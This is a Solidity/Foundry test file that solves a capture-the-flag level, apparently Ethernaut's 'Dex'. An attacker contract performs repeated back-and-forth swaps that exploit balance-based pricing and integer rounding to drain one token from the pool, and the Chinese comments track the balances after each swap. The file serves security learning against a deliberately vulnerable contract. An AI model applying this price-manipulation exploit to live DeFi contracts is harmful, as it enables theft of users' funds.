// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {DexFactory} from "../src/levels/DexFactory.sol";
import {Dex} from "../src/levels/Dex.sol";
import {IERC20} from "openzeppelin-contracts-08/token/ERC20/IERC20.sol";

// 价格操纵：池内余额即价格 → swap 自身移动价格，配合整数向下取整抽干流动性
contract DexAttacker {
    function pwn(Dex dex, address t1, address t2) external {
        IERC20(t1).approve(address(dex), type(uint256).max);
        IERC20(t2).approve(address(dex), type(uint256).max);

        dex.swap(t1, t2, 10); // dex: 110/90,  attacker: 0/20
        dex.swap(t2, t1, 20); // dex: 86/110,  attacker: 24/0
        dex.swap(t1, t2, 24); // dex: 110/80,  attacker: 0/30
        dex.swap(t2, t1, 30); // dex: 69/110,  attacker: 41/0
        dex.swap(t1, t2, 41); // dex: 110/45,  attacker: 0/65
        dex.swap(t2, t1, 45); // 45*110/45=110 → 抽干 token1
    }
}

// Level 22: Dex
// getSwapPrice 用池内余额做价格且无滑点限制 → 来回 swap 把池子抽干
contract Level22_Dex_Test is Test {
    address public player = makeAddr("player");
    DexFactory public factory;
    Dex public instance;

    function setUp() public {
        factory = new DexFactory();
        instance = Dex(factory.createInstance(player));

        assertEq(IERC20(instance.token1()).balanceOf(address(instance)), 100);
        assertEq(IERC20(instance.token2()).balanceOf(address(instance)), 100);
    }

    function test_Solve() public {
        address t1 = instance.token1();
        address t2 = instance.token2();

        // player 把手里的 10/10 转给攻击合约
        DexAttacker attacker = new DexAttacker();
        vm.startPrank(player);
        IERC20(t1).transfer(address(attacker), 10);
        IERC20(t2).transfer(address(attacker), 10);
        vm.stopPrank();

        attacker.pwn(instance, t1, t2);

        assertEq(IERC20(t1).balanceOf(address(instance)), 0, "token1 not drained");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 22 not cleared"
        );
    }
}
